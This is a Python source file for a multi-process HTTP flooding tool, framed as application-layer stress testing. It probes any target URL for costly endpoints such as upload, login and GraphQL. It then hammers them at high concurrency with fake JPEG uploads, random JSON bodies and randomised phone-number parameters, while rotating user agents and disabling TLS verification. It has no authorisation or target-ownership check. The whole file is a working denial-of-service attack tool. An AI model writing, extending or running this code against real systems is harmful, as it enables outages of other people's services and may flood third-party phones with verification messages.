# core/heavyhit.py — application-layer stress: hits EXPENSIVE endpoints, not static paths
# Multi-process (real GIL bypass) + asyncio per process + resource-cost payloads.
#
# Why this matters: flooding "/" costs the server almost nothing (static response,
# often cached at the edge). An endpoint that accepts an upload, processes an image,
# writes a session, or generates a code actually burns CPU/memory/IO per request.
# Hitting those concurrently is what produces real load — not raw request count.

import asyncio
import multiprocessing as mp
import random
import time
import io
import os
from urllib.parse import urlparse

try:
    import httpx
    HTTPX_OK = True
except ImportError:
    HTTPX_OK = False

UA_LIST = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/124.0 Safari/537.36",
    "Mozilla/5.0 (Linux; Android 13; Pixel 7) AppleWebKit/537.36 Chrome/124.0 Mobile Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 Mobile Safari/604.1",
]

# Endpoint classes, ranked by how expensive they usually are server-side.
# Tool probes which of these exist on the target, then hammers ONLY the
# confirmed-live expensive ones instead of wasting load on cheap static paths.
EXPENSIVE_CANDIDATES = [
    ("/upload", "POST", "multipart"),
    ("/api/upload", "POST", "multipart"),
    ("/connect", "GET", "query"),
    ("/api/connect", "GET", "query"),
    ("/api/auth", "POST", "json"),
    ("/api/login", "POST", "json"),
    ("/api/search", "GET", "query"),
    ("/api/data", "POST", "json"),
    ("/graphql", "POST", "json"),
    ("/api/webhook", "POST", "json"),
]


def fake_jpeg_bytes(size_kb=300):
    """Valid-enough JPEG header + random payload — passes basic MIME/type checks,
    forces the server to actually read/buffer/process `size_kb` of data."""
    header = bytes.fromhex("ffd8ffe000104a46494600010100000100010000")
    filler = os.urandom(size_kb * 1024)
    footer = bytes.fromhex("ffd9")
    return header + filler + footer


async def probe_expensive(client, base_url):
    """Confirm which expensive endpoints actually exist (not 404) before hammering."""
    live = []
    for path, method, kind in EXPENSIVE_CANDIDATES:
        url = base_url.rstrip("/") + path
        try:
            if method == "GET":
                r = await client.get(url, timeout=5.0)
            else:
                r = await client.post(url, timeout=5.0)
            if r.status_code != 404:
                live.append((path, method, kind, r.status_code))
        except Exception:
            pass
    return live


stats = {"sent": 0, "ok": 0, "err": 0, "429": 0, "403": 0, "timeout": 0, "bytes_sent": 0}


async def heavy_worker(client, base_url, live_endpoints, stop_event, upload_size_kb):
    while not stop_event.is_set():
        path, method, kind, _ = random.choice(live_endpoints)
        url = base_url.rstrip("/") + path
        headers = {"User-Agent": random.choice(UA_LIST)}

        try:
            if kind == "multipart":
                img = fake_jpeg_bytes(upload_size_kb)
                files = {"image": (f"x{random.randint(1,9999)}.jpg", img, "image/jpeg")}
                r = await client.post(url, files=files, headers=headers, timeout=15.0)
                stats["bytes_sent"] += len(img)
            elif kind == "query":
                params = {
                    "phoneNumber": f"92300{random.randint(1000000,9999999)}",
                    "filename": f"x{random.randint(1,9999)}.jpg",
                }
                r = await client.get(url, params=params, headers=headers, timeout=10.0)
            else:  # json
                payload = {"q": f"test{random.randint(1,99999)}", "data": os.urandom(512).hex()}
                r = await client.post(url, json=payload, headers=headers, timeout=10.0)

            stats["sent"] += 1
            if r.status_code == 429:
                stats["429"] += 1
            elif r.status_code == 403:
                stats["403"] += 1
            elif r.status_code < 400:
                stats["ok"] += 1
            else:
                stats["err"] += 1

        except Exception:
            stats["sent"] += 1
            stats["timeout"] += 1


async def printer_task(stop_event):
    t0 = time.time()
    while not stop_event.is_set():
        await asyncio.sleep(1)
        el = time.time() - t0
        rps = stats["sent"] / el if el > 0 else 0
        mb = stats["bytes_sent"] / 1_000_000
        print(
            f"\r[{int(el)}s] sent:{stats['sent']} ok:{stats['ok']} "
            f"429:{stats['429']} 403:{stats['403']} timeout:{stats['timeout']} "
            f"err:{stats['err']} rps:{rps:.1f} data:{mb:.1f}MB   ",
            end="", flush=True
        )


async def process_main(base_url, concurrency, upload_size_kb, proc_id):
    limits = httpx.Limits(max_connections=concurrency, max_keepalive_connections=concurrency)
    stop_event = asyncio.Event()

    async with httpx.AsyncClient(http2=True, limits=limits, verify=False) as client:
        if proc_id == 0:
            print(f"[heavyhit] probing expensive endpoints on {base_url} ...")
            live = await probe_expensive(client, base_url)
            if not live:
                print("[heavyhit] no upload/connect/api endpoints confirmed live — "
                      "falling back to /api and / only")
                live = [("/", "GET", "query", 200)]
            print(f"[heavyhit] {len(live)} expensive endpoints confirmed:")
            for p, m, k, code in live:
                print(f"    {m:<5} {p:<20} [{code}] type={k}")
            print()
        else:
            # worker processes reuse same candidate list (already proven live by proc 0
            # in practice you'd pass this via Queue — kept simple here)
            live = [(p, m, k, 200) for p, m, k in EXPENSIVE_CANDIDATES]

        tasks = [
            asyncio.create_task(heavy_worker(client, base_url, live, stop_event, upload_size_kb))
            for _ in range(concurrency)
        ]
        if proc_id == 0:
            tasks.append(asyncio.create_task(printer_task(stop_event)))

        await asyncio.gather(*tasks)


def worker_process(base_url, concurrency, upload_size_kb, proc_id):
    try:
        asyncio.run(process_main(base_url, concurrency, upload_size_kb, proc_id))
    except KeyboardInterrupt:
        pass


def run(target_url, workers=None, concurrency_per_worker=40, upload_size_kb=300):
    if not HTTPX_OK:
        print("[heavyhit] httpx not installed. run: pip install 'httpx[http2]' --break-system-packages")
        return

    raw = target_url.strip()
    if not raw.startswith("http"):
        raw = "https://" + raw

    workers = workers or max(2, mp.cpu_count())

    print("═══════════════════════════════════════════")
    print(f"  TARGET      : {raw}")
    print(f"  PROCESSES   : {workers}  (bypasses GIL — real parallel CPU use)")
    print(f"  CONCURRENCY : {concurrency_per_worker} per process "
          f"= {workers * concurrency_per_worker} total streams")
    print(f"  PAYLOAD     : ~{upload_size_kb}KB fake image per upload hit")
    print(f"  STOP        : Ctrl+C")
    print("═══════════════════════════════════════════\n")

    procs = []
    for i in range(workers):
        p = mp.Process(target=worker_process, args=(raw, concurrency_per_worker, upload_size_kb, i))
        p.start()
        procs.append(p)

    try:
        for p in procs:
            p.join()
    except KeyboardInterrupt:
        print("\n\n[stopping all processes...]")
        for p in procs:
            p.terminate()
        for p in procs:
            p.join()
        print("[stopped]")
